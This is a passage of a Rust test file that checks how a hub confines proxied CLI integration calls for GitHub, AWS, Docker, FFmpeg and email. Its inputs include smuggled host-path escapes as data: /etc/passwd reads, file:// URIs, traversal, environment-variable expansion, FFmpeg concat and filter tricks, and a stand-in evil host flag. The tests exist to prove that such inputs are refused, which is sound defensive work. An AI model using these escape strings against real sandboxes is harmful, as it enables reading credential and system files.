        let args = json!({ "integration": "helped", "args": ["api", "tools"] });
        if let Some(why) = why {
            let refused = w.refused(EXEC_TOOL, args).await;
            assert!(refused.contains(why), "{refused}");
            assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");
            // Nor is its owner asked to turn a switch on that opens nothing.
            w.client.done("integration.update", json!({ "connection": row, "proxy_allowed": false }));
            assert!(w.refused(EXEC_TOOL, json!({ "integration": "helped", "args": ["api", "tools"] })).await.contains("only on the machine that keeps it"), "{name}");
            assert!(w.refused("integration_request_access", json!({ "integration": "helped", "reason": "api" })).await.contains("turned off Other machines and sandboxes"), "{name}");
            continue;
        }
        let call = w.call(EXEC_TOOL, args).await;
        let order = w.studio_runs("tools\n").await;
        let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
        assert!(run.proxied);
        assert_eq!(run.allowed_unix_sockets, words(&sockets), "as written, for the studio to find and hold");
        assert_eq!(w.result(&call).await.error, None);
    }
}

/// The shipped Email called from elsewhere: its order names Pill's own
/// `pill-printenv` (to a machine without it, the system's), its
/// mail ports and those its profile's own server gives, to a machine that
/// says it reaches them; one from before is told to update, and a profile
/// whose server is on a port no call may name is refused as that. Neither
/// is sent anything.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn emails_ports_go_only_to_a_machine_that_reaches_them() {
    let before = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_HELPERS_FEATURE, INTEGRATION_EGRESS_USER_NETNS_FEATURE];
    let now: Vec<&str> = before.iter().copied().chain([INTEGRATION_EGRESS_PORTS_FEATURE]).collect();
    let server = |smtp_port: &str| json!({ "email": "me@example.com", "imap_host": "imap.example.com", "smtp_host": "smtp.example.com", "smtp_port": smtp_port });
    let latest: Vec<&str> = now.iter().copied().chain([INTEGRATION_SECRET_ENV_HELPER_FEATURE]).collect();
    for (name, features, reaches, helper) in [("integrations-proxy-ports-old", &before[..], false, None), ("integrations-proxy-ports", &now[..], true, None), ("integrations-proxy-ports-helper", &latest[..], true, Some("/opt/pill/bin/pill-printenv"))] {
        let mut w = World::open_with(name, features, Runs::Laptop, |hub, plugins, _| {
            with_shipped(plugins, "emails");
            hub.stop();
            hub.start_again();
        })
        .await;
        let studio = w.studio_id.clone();
        w.client.done("integration.connect", json!({ "integration_id": "emails", "default_node": studio }));
        for (slug, smtp_port) in [("own", "2525"), ("plain", "25")] {
            let made = w.client.created("integration.profile_add", json!({ "integration_id": "emails", "name": slug, "slug": slug, "provider": "custom", "fields": server(smtp_port), "capability_tier": "standard" }));
            w.hub.signed_in(&made);
        }
        w.grant("emails", "standard");
        let catalog = {
            let mut client = w.hub.client();
            tokio::task::spawn_blocking(move || client.try_get("read", json!({ "name": "integration.catalog", "args": {} }))).await.unwrap().unwrap()
        };
        let caps = &catalog["node_capabilities"][&studio];
        assert_eq!((&caps["exec_helpers"], &caps["egress_ports"]), (&json!(true), &json!(reaches)), "{caps}");
        let args = |profile: &str| json!({ "integration": "emails", "profile": profile, "args": ["account", "check"] });
        let refused = w.refused(EXEC_TOOL, args("plain")).await;
        assert!(refused.contains("port 25 is not one a call from elsewhere may reach") && !refused.contains("update"), "{refused}");
        if !reaches {
            let refused = w.refused(EXEC_TOOL, args("own")).await;
            assert!(refused.contains("from before integrations' declared network ports: update this machine's pill.dev, then retry"), "{refused}");
        }
        assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");
        if !reaches {
            continue;
        }
        let call = w.call(EXEC_TOOL, args("own")).await;
        let order = w.studio_runs("ok\n").await;
        let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
        assert!(run.proxied && run.exec_helpers == words(&[if helper.is_some() { "pill-printenv" } else { "printenv" }]), "{run:?}");
        // Its config names the same program: by where the machine has it, or
        // the system's by name, with nothing of the machine's to fill in.
        let config = run.seed_files[0].render_with("/p", helper).unwrap();
        assert_eq!(config.matches(&format!("command = [\"{}\", \"HIMALAYA_PASSWORD\"]", helper.unwrap_or("printenv"))).count(), 2, "{config}");
        assert_eq!(run.seed_files[0].render("/p").is_ok(), helper.is_none());
        let port = |port, security| EgressPort { port, security };
        assert_eq!(run.egress_ports, [port(993, EgressPortSecurity::Tls), port(587, EgressPortSecurity::SmtpStarttls), port(2525, EgressPortSecurity::SmtpStarttls)]);
        assert!(["imap.gmail.com", "imap.example.com", "smtp.example.com"].iter().all(|host| run.allowed_hosts.iter().any(|allowed| allowed == host)), "{:?}", run.allowed_hosts);
        assert_eq!(w.result(&call).await.error, None);
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn blocked_flags_and_the_owners_proxy_choice_are_held_by_the_hub() {
    let mut w = World::open("integrations-proxy-a3b", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard");
    // A caller's blocked flag is refused before any machine is asked.
    let refused = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["api", "--hostname=evil.example", "user"] })).await;
    assert!(refused.contains("--hostname"), "{refused}");
    // #19298: a word naming a host path is refused by the hub too, and
    // the host is never sent the call (its node refuses it again).
    let refused = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["api", "--input", "fileb:///etc/hosts"] })).await;
    assert!(refused.contains("`fileb:///etc/hosts` names a path outside this run's own folder"), "{refused}");
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");
    // The order carries the flags, so the studio holds them too.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"] })).await;
    let order = w.studio_runs("ok\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    // GitHub's own (`alias set`, `auth status`) and the copy's `api --hostname`.
    assert_eq!(run.blocked_flags.len(), 5, "{:?}", run.blocked_flags);
    assert!(run.blocked_flags.iter().any(|rule| rule.flag == "--show-token") && run.blocked_flags.iter().any(|rule| rule.flag == "--hostname"), "{:?}", run.blocked_flags);
    assert_eq!(w.result(&call).await.error, None);

    // Docker is a machine's own: reached from here by default (`#26009`),
    // and contained on its host. The owner's off (Rulings 36, 42) holds it
    // there, and a call from here asks the owner instead of running.
    let connection = w.client.created("integration.connect", json!({ "integration_id": "docker", "default_node": studio }));
    w.grant("docker", "standard");
    let call = w.call(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await;
    let order = w.studio_runs("CONTAINER ID\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.proxied, "on by default, a call from elsewhere is still held in its own folder on the host");
    assert_eq!(w.result(&call).await.error, None);
    w.client.done("integration.update", json!({ "connection": connection, "proxy_allowed": false }));
    assert_eq!(w.answered(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await["asked"].as_bool(), Some(true));
    // Back to the default: on.
    w.client.done("integration.update", json!({ "connection": connection, "clear": ["proxy_allowed"] }));
    let call = w.call(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await;
    let order = w.studio_runs("CONTAINER ID\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.proxied);
    assert_eq!(w.result(&call).await.error, None);
}

/// AWS's resource-key `runtime.non_path_flags` reach the plan, so the
/// reported proxied `aws ssm get-parameters --names /a /b /c` passes the
/// check the hub and the node both run, while a path behind any other flag
/// or operation, a list ended by `--` or `--cli-input-json`, a global flag
/// before the operation, and every host path inside a key are still
/// refused. An older hub's run, with no rules, is held to the full check.
#[test]
fn a_planned_aws_resource_key_passes_and_a_path_behind_it_does_not() {
    use pill_proto::integrations_exec::{proxied_escaping_word, EscapeOptions};
    let catalog = Catalog::load(&plugins());
    let aws = catalog.get("aws").expect("aws is bundled");
    let check = |argv: &[&str]| {
        let mut run = plan_run(aws, "work", &words(argv)).unwrap_or_else(|why| panic!("{argv:?}: {why}"));
        run.proxied = true;
        proxied_escaping_word(&run.argv, EscapeOptions::of_run(&run), &run.non_path_flags).cloned()
    };
    let reported = ["ssm", "get-parameters", "--names", "/crpko/dev/release-git-shas/reporting", "/crpko/dev/release-image-digests/reporting", "/crpko/dev/release-tags/reporting", "--region", "ap-south-1"];
    let run = plan_run(aws, "work", &words(&reported)).unwrap();
    let names = run.non_path_flags.iter().find(|rule| rule.flag == "--names" && rule.subcommand.as_deref() == Some(&words(&["ssm", "get-parameters"])[..])).expect("carried to the node");
    assert!(names.allow_leading_slash && names.multiple, "{names:?}");
    assert!(run.non_path_flags.iter().all(|rule| rule.subcommand.is_some()), "never everywhere");
    assert_eq!(check(&reported), None);
    assert_eq!(proxied_escaping_word(&run.argv, EscapeOptions::of_run(&run), &[]).map(String::as_str), Some(reported[3]), "an older hub's run: the full check");
    for ok in [
        &["ssm", "get-parameter", "--name", "/app/dev/db-url", "--with-decryption", "--region", "ap-south-1"][..],
        &["ssm", "get-parameter", "--name=/app/dev/db-url"],
        &["ssm", "get-parameters-by-path", "--path", "/app/dev/", "--recursive"],
        &["ssm", "describe-parameters", "--parameter-filters", "Key=Name,Option=BeginsWith,Values=/crpko/"],
        &["logs", "filter-log-events", "--log-group-name", "/aws/lambda/fn", "--filter-pattern", "ERROR"],
        &["logs", "start-query", "--log-group-names", "/aws/lambda/a", "/aws/lambda/b", "--start-time", "1", "--end-time", "2", "--query-string", "fields @message"],
        &["iam", "list-roles", "--path-prefix", "/"],
        &["iam", "create-role", "--role-name", "r", "--path", "/service-role/", "--assume-role-policy-document", "{}"],
        &["secretsmanager", "get-secret-value", "--secret-id", "/app/dev/db"],
    ] {
        assert_eq!(check(ok), None, "{ok:?}");
    }
    for (bad, word) in [
        (&["s3", "cp", "/etc/passwd", "s3://b/k"][..], "/etc/passwd"),
        (&["--region", "ap-south-1", "ssm", "get-parameters", "--names", "/ok"], "/ok"),
        (&["ssm", "put-parameter", "--name", "/ok", "--value", "/etc/passwd"], "/etc/passwd"),
        (&["ssm", "get-parameters", "--names", "/ok", "--cli-input-json", "file:///etc/passwd"], "file:///etc/passwd"),
        (&["ssm", "get-parameters", "--names", "/ok", "--", "/etc/passwd"], "/etc/passwd"),
        (&["ssm", "get-parameters", "--names=/a", "/b"], "/b"),
        (&["ssm", "get-parameter", "--name", "/crpko/../etc/passwd"], "/crpko/../etc/passwd"),
        (&["ssm", "get-parameter", "--name", "//etc/passwd"], "//etc/passwd"),
        (&["ssm", "get-parameter", "--name", " /etc/passwd"], " /etc/passwd"),
        (&["ssm", "get-parameter", "--name", "/a,file:///etc/passwd"], "/a,file:///etc/passwd"),
        (&["ssm", "get-parameter", "--name", "/a@/etc/passwd"], "/a@/etc/passwd"),
        (&["ssm", "get-parameters", "--names", "/ok", "~/x"], "~/x"),
        (&["iam", "list-roles", "--path-prefix", "/.."], "/.."),
        (&["secretsmanager", "get-secret-value", "--secret-id", "file://secret"], "file://secret"),
        (&["ssm", "describe-parameters", "--parameter-filters", "Key=Name,Values@=file://notes.txt"], "Key=Name,Values@=file://notes.txt"),
        (&["ssm", "describe-parameters", "--parameter-filters", "Key@=fileb://x"], "Key@=fileb://x"),
        (&["ssm", "describe-parameters", "--parameter-filters", "Key=Type,Values=SecureString", "Key=Name,Values@=file://notes.txt"], "Key=Name,Values@=file://notes.txt"),
        (&["ssm", "describe-parameters", "--parameter-filters=Key@=file://x"], "--parameter-filters=Key@=file://x"),
        (&["ssm", "get-parameters", "--names", "/ok", "Key@=fileb://x"], "Key@=fileb://x"),
    ] {
        assert_eq!(check(bad).as_deref(), Some(word), "{bad:?}");
    }
}

/// AWS's resource keys from another machine: the reported
/// `ssm get-parameters --names /a /b /c` is sent the host as asked, its
/// manifest's scoped rules riding the order so the host reads them again,
/// while a path behind another flag or operation, a list ended by `--` or
/// `--cli-input-json`, an attached value's next word and a host path inside
/// a key are refused before any machine is asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_aws_resource_key_from_elsewhere_is_sent_and_a_host_path_behind_it_is_not() {
    let mut w = World::open("integrations-proxy-aws-keys", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "aws", "default_node": studio }));
    let work = w.client.created("integration.profile_add", json!({ "integration_id": "aws", "name": "Work", "slug": "work", "account_label": "octo", "capability_tier": "admin", "fields": { "access_key_id": "AKIAEXAMPLE" } }));
    w.hub.signed_in(&work);
    w.grant("aws", "standard");

    let reported = ["ssm", "get-parameters", "--names", "/crpko/dev/release-git-shas/reporting", "/crpko/dev/release-image-digests/reporting", "/crpko/dev/release-tags/reporting", "--region", "ap-south-1"];
    let call = w.call(EXEC_TOOL, json!({ "integration": "aws", "args": reported })).await;
    let order = w.studio_runs_for(&call, "{\"Parameters\":[]}").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.proxied && run.program == "aws", "{run:?}");
    assert_eq!(run.argv, words(&reported), "the words as asked");
    let names = run.non_path_flags.iter().find(|rule| rule.flag == "--names" && rule.subcommand.as_deref() == Some(&words(&["ssm", "get-parameters"])[..]));
    assert!(names.is_some_and(|rule| rule.allow_leading_slash && rule.multiple), "carried to the host, which reads them again: {:?}", run.non_path_flags);
    assert_eq!(w.result(&call).await.error, None);
    let call = w.call(EXEC_TOOL, json!({ "integration": "aws", "args": ["iam", "list-roles", "--path-prefix", "/"] })).await;
    let order = w.studio_runs_for(&call, "{}").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.argv == words(&["iam", "list-roles", "--path-prefix", "/"])), "{:?}", order.op);
    assert_eq!(w.result(&call).await.error, None);

    for (asked, word) in [
        (&["s3", "cp", "/etc/passwd", "s3://b/k"][..], "/etc/passwd"),
        (&["--region", "ap-south-1", "ssm", "get-parameters", "--names", "/ok"], "/ok"),
        (&["ssm", "put-parameter", "--name", "/ok", "--value", "/etc/passwd"], "/etc/passwd"),
        (&["ssm", "get-parameters", "--names", "/ok", "--cli-input-json", "file:///etc/passwd"], "file:///etc/passwd"),
        (&["ssm", "get-parameters", "--names", "/ok", "--", "/etc/passwd"], "/etc/passwd"),
        (&["ssm", "get-parameters", "--names=/a", "/b"], "/b"),
        (&["ssm", "get-parameter", "--name", "/crpko/../etc/passwd"], "/crpko/../etc/passwd"),
        (&["ssm", "get-parameter", "--name", "//etc/passwd"], "//etc/passwd"),
        (&["ssm", "get-parameter", "--name", "/a@/etc/passwd"], "/a@/etc/passwd"),
        (&["ssm", "describe-parameters", "--parameter-filters", "Key=Name,Values@=file://notes.txt"], "Key=Name,Values@=file://notes.txt"),
        (&["ssm", "describe-parameters", "--parameter-filters", "Key=Type,Values=SecureString", "Key@=fileb://x"], "Key@=fileb://x"),
    ] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "aws", "args": asked })).await;
        assert!(why.contains(&format!("`{word}` names a path outside this run's own folder")), "{asked:?}: {why}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");
}

/// AWS from another machine with what it is to read piped to it: a remote
/// script in `--parameters`, and exactly `file:///dev/stdin` behind any flag,
/// go to the host word for word with the call's own `stdin`; any other
/// address, and that one at Read-only, is refused before any machine is asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_aws_call_from_elsewhere_reads_its_own_input_by_name_and_no_host_file() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_STDIN_FEATURE];
    let mut w = World::open("integrations-proxy-aws-stdin", &features, Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "aws", "default_node": studio }));
    let work = w.client.created("integration.profile_add", json!({ "integration_id": "aws", "name": "Work", "slug": "work", "account_label": "octo", "capability_tier": "admin", "fields": { "access_key_id": "AKIAEXAMPLE" } }));
    w.hub.signed_in(&work);
    w.grant("aws", "standard");

    let script = r#"{"commands":["DIR=/opt/kafka; OUT=/tmp/probe.json; cat /tmp/x"]}"#;
    let template = "{\"UserData\":\"#!/bin/bash\\nX=/etc/systemd/system ${EndUtc} ../x\"}";
    for (asked, stdin) in [
        (&["ssm", "send-command", "--document-name", "AWS-RunShellScript", "--parameters", script][..], None),
        (&["ssm", "send-command", "--parameters", "file:///dev/stdin"], Some(script)),
        // The path check lets the word by; AWS CLI itself reads this flag's
        // value twice, so it fails on a pipe (the manifest's notes say so).
        (&["ssm", "get-parameter", "--cli-input-json", "file:///dev/stdin"], Some("{\"Name\":\"/a\"}")),
        (&["cloudformation", "validate-template", "--template-body", "file:///dev/stdin"], Some(template)),
        (&["cloudformation", "create-change-set", "--stack-name", "s", "--change-set-name", "c", "--template-body=file:///dev/stdin"], Some(template)),
    ] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "aws", "args": asked, "stdin": stdin })).await;
        let order = w.studio_runs_for(&call, "{}").await;
        let IntegrationOp::Exec { run, stdin: sent, .. } = &order.op else { panic!("{:?}", order.op) };
        assert!(run.proxied && !run.disallow_stdin && run.argv == words(asked), "{run:?}");
        assert_eq!(sent.as_deref(), stdin, "{asked:?}");
        assert_eq!(w.result(&call).await.error, None);
    }
    for (asked, word) in [
        (&["ssm", "send-command", "--parameters", "commands@=file:///etc/passwd"][..], "commands@=file:///etc/passwd"),
        (&["ssm", "send-command", "--parameters", "commands@=file://notes.txt"], "commands@=file://notes.txt"),
        (&["cloudformation", "validate-template", "--template-body", "file://stack.json"], "file://stack.json"),
        (&["cloudformation", "validate-template", "--template-body", "file:///dev/fd/0"], "file:///dev/fd/0"),
        (&["cloudformation", "validate-template", "--template-body", "file:///dev/stdin/"], "file:///dev/stdin/"),
    ] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "aws", "args": asked, "stdin": "{}" })).await;
        assert!(why.contains(&format!("`{word}` names a path outside this run's own folder")), "{asked:?}: {why}");
    }
    // At Read-only, one of its own commands: no input to name, given or not.
    w.grant("aws", "read_only");
    let summary = ["cloudformation", "get-template-summary", "--template-body", "file:///dev/stdin"];
    let why = w.refused(EXEC_TOOL, json!({ "integration": "aws", "args": summary })).await;
    assert!(why.contains("`file:///dev/stdin` names a path outside this run's own folder"), "{why}");
    let why = w.refused(EXEC_TOOL, json!({ "integration": "aws", "args": summary, "stdin": template })).await;
    assert!(why.contains("takes no `stdin` at read-only"), "{why}");
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");
}

/// A GitHub search for a leading-`/` term from another machine: the reported
/// `gh search code /tx/info` is sent the host word for word, its manifest's
/// positional rules riding the order so the host reads them again, while a
/// path in a flag's value, after a switch, inside the term or behind another
/// subcommand is refused before any machine is asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_github_search_for_a_leading_slash_is_sent_and_a_host_path_beside_it_is_not() {
    let mut w = World::open("integrations-proxy-gh-search", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard");
    let reported = ["search", "code", "/tx/info", "--owner", "Equicom-Crypto", "--limit", "30", "--json", "repository,path"];
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": reported })).await;
    let order = w.studio_runs_for(&call, "[]").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.proxied && run.program == "gh", "{run:?}");
    assert_eq!(run.argv, words(&reported), "the words as asked");
    let rule = run.non_path_positionals.iter().find(|rule| rule.subcommand == words(&["search", "code"]));
    assert!(rule.is_some_and(|rule| rule.allow_leading_slash && rule.value_flags.iter().any(|flag| flag == "--owner")), "carried to the host, which reads them again: {:?}", run.non_path_positionals);
    assert_eq!(w.result(&call).await.error, None);

    for (asked, word) in [
        (&["search", "code", "/ok", "--owner", "/etc/passwd"][..], "/etc/passwd"),
        (&["search", "code", "--web", "/etc/passwd"], "/etc/passwd"),
        (&["search", "code", "--template", "--input", "/etc/passwd"], "/etc/passwd"),
        (&["search", "code", "--owner", "--", "/etc/passwd"], "/etc/passwd"),
        (&["search", "code", "/a/../etc/passwd"], "/a/../etc/passwd"),
        (&["search", "code", "file:/etc/passwd"], "file:/etc/passwd"),
        (&["gist", "create", "/etc/passwd"], "/etc/passwd"),
    ] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": asked })).await;
        assert!(why.contains(&format!("`{word}` names a path outside this run's own folder")), "{asked:?}: {why}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");
}

/// `#19298` Review 2 m2/m3 and `#25091` Step 4: what every proxied call is
/// held to (`..:`, `${UNSET:-/x}`, `%NAME%`) is refused by the hub before
/// any machine is asked, while a manifest with neither switch passes a
/// search's `path:/src` and an Ensembl region; a bare `$HOME` where the
/// manifest sets `runtime.block_bare_env_vars`, and a coder path where it
/// sets `runtime.block_coder_paths` (FFmpeg as shipped), are refused too,
/// each switch riding the order so the host refuses them again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_coder_path_a_drive_relative_path_or_a_bare_variable_is_never_sent_to_the_host() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    // GitHub as opted in: neither switch.
    let mut w = World::open("integrations-proxy-residuals-off", &features, Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard");
    for bad in ["..:/host", "${UNSET:-/etc/passwd}", "./..${HOME}", "%USERPROFILE%\\x"] {
        let refused = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["api", "repos/o/r", bad] })).await;
        assert!(refused.contains(&format!("`{bad}` names a path outside this run's own folder")), "{bad}: {refused}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["search", "code", "path:/src", "resource_name:/api/users", "X:100-200", "$HOME"] })).await;
    let order = w.studio_runs("ok\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.proxied && !run.block_coder_paths && !run.block_bare_env_vars, "neither switch: a search's words go");
    assert_eq!(run.argv, words(&["search", "code", "path:/src", "resource_name:/api/users", "X:100-200", "$HOME"]));
    assert_eq!(w.result(&call).await.error, None);

    // GitHub blocking bare variables, and FFmpeg as shipped (coder paths
    // blocked), opted in for other machines.
    let mut w = World::open_with("integrations-proxy-residuals", &features, Runs::Laptop, |hub, plugins, _| {
        let file = plugins.join("integrations/github/pill-plugin.json");
        let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
        manifest["runtime"]["block_bare_env_vars"] = json!(true);
        std::fs::write(&file, manifest.to_string()).unwrap();
        let mut ffmpeg: Value = serde_json::from_str(&std::fs::read_to_string(self::plugins().join("integrations/ffmpeg/pill-plugin.json")).unwrap()).unwrap();
        assert_eq!(ffmpeg["runtime"]["block_coder_paths"], json!(true), "as shipped");
        ffmpeg["runtime"]["proxy_allowed"] = json!(true);
        let to = plugins.join("integrations/ffmpeg");
        std::fs::create_dir_all(&to).unwrap();
        std::fs::write(to.join("pill-plugin.json"), ffmpeg.to_string()).unwrap();
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard");
    w.connect("ffmpeg", &studio, None, "standard");
    for (integration, bad) in [
        ("github", "$HOME"),
        ("github", "--input=$HOME"),
        ("github", "-d$HOME"),
        ("github", "$HOME.bak"),
        ("github", "${TMPDIR}x"),
        ("ffmpeg", "text:/etc/passwd"),
        ("ffmpeg", "text://etc/passwd"),
        ("ffmpeg", "concat:/a|/b"),
        ("ffmpeg", "concat:local.mp4|/etc/passwd"),
        ("ffmpeg", "concat:data:,'|/etc/passwd"),
        ("ffmpeg", "subfile,,start,0,end,100,:/etc/passwd"),
        ("ffmpeg", "8BIM:/etc/passwd"),
        ("ffmpeg", "--in:text:/etc/passwd"),
        ("ffmpeg", "C:\\Windows"),
        ("ffmpeg", "..:/host"),
        // Split by quoting FFmpeg takes out before it opens them.
        ("ffmpeg", "amovie=.\\./x.wav"),
        ("ffmpeg", "amovie='.'./x.wav"),
        ("ffmpeg", "amovie=conc'at'\\:a.wav|/etc/passwd"),
        ("ffmpeg", "amovie=conc\\'at:a.wav|/etc/passwd\\'"),
        ("ffmpeg", "subtitles=x.srt:fontsdir=./'..'"),
        ("ffmpeg", "subtitles=x.srt:fontsdir='..',null"),
    ] {
        let args = if integration == "github" { json!(["api", "repos/o/r", bad]) } else { json!(["-i", bad, "out.mp4"]) };
        let refused = w.refused(EXEC_TOOL, json!({ "integration": integration, "args": args })).await;
        // FFmpeg's manifest also refuses a `data:,` URI itself (it can hide
        // a path), whichever check reads the word first.
        let by_path = refused.contains(&format!("`{bad}` names a path outside this run's own folder"));
        assert!(by_path || (bad.contains("data:,") && refused.contains("argument holding `data:,`")), "{integration} {bad}: {refused}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");
    // What names no host path goes, the switches riding the orders.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list", "--search", "costs $50", "--head", "owner:feat/branch", "path:/src"] })).await;
    let order = w.studio_runs("ok\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.proxied && run.block_bare_env_vars && !run.block_coder_paths, "carried to the host, which checks again");
    assert_eq!(w.result(&call).await.error, None);
    let call = w.call(EXEC_TOOL, json!({ "integration": "ffmpeg", "args": ["-ss", "00:00:05", "-i", "in.mp4", "-map", "0:v:0", "-c:V:0", "libx264", "out.mp4"] })).await;
    let order = w.studio_runs("ok\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.proxied && run.block_coder_paths && !run.block_bare_env_vars && run.program == "ffmpeg", "carried to the host, which checks again");
    assert_eq!(w.result(&call).await.error, None);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_extension_is_paired_only_from_its_machines_screen_and_its_store_is_the_manifests() {
    use pill_proto::integrations_exec::{ExtensionPairStatus, HostProof, PairLink};
    let mut w = World::open("integrations-proxy-pair", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "your-browser", "default_node": studio }));
    let proof = "ab".repeat(32);
    let refused = |said: Value| said.to_string();

    // No proof, or an empty one: refused by the hub, the studio never
    // asked; a client's own `client_on_host` is never believed.
    for args in [json!({ "integration": "your-browser", "step": "start", "client_on_host": true }), json!({ "integration": "your-browser", "step": "start", "host_proof": "" }), json!({ "integration": "your-browser", "step": "open_store", "browser": "chrome" })] {
        let said = w.pair_cmd(args.clone()).await.unwrap().unwrap_err();
        assert!(refused(said.clone()).contains("Open Pill on the studio"), "{args}: {said}");
    }

    // A proof the studio says is not its own (of its length, or not):
    // refused, nothing started.
    for wrong in ["cd".repeat(32), "ab".to_owned()] {
        let asked = w.pair_cmd(json!({ "integration": "your-browser", "step": "start", "host_proof": wrong }));
        let check = w.studio_answers(IntegrationResult::HostChecked { on_host: false }).await;
        assert!(matches!(&check.op, IntegrationOp::HostCheck { host_proof: Some(HostProof(p)) } if *p == wrong), "{:?}", check.op);
        assert!(refused(asked.await.unwrap().unwrap_err()).contains("Open Pill on the studio"));
    }
    // A studio that checks the proof again at the step and finds it is
    // not its own: the same words.
    let asked = w.pair_cmd(json!({ "integration": "your-browser", "step": "start", "host_proof": proof }));
    w.studio_answers(IntegrationResult::HostChecked { on_host: true }).await;
    w.studio_answers(IntegrationResult::Refused { reason: "not_on_host: open Pill on this machine to set up its browser".into() }).await;
    assert!(refused(asked.await.unwrap().unwrap_err()).contains("Open Pill on the studio"));

    // Its own: the link is made, on the studio's clipboard.
    let asked = w.pair_cmd(json!({ "integration": "your-browser", "step": "start", "host_proof": proof, "replace_browser_id": "b-1" }));
    w.studio_answers(IntegrationResult::HostChecked { on_host: true }).await;
    let start = w.studio_answers(IntegrationResult::PairStarted { copied_on_host: true, expires_at: 1, pair_link: None }).await;
    let IntegrationOp::ExtensionPairStart { pair, replace_browser_id, host_proof } = &start.op else { panic!("{:?}", start.op) };
    assert_eq!(replace_browser_id.as_deref(), Some("b-1"));
    assert!(host_proof.is_some(), "the studio checks the proof again");
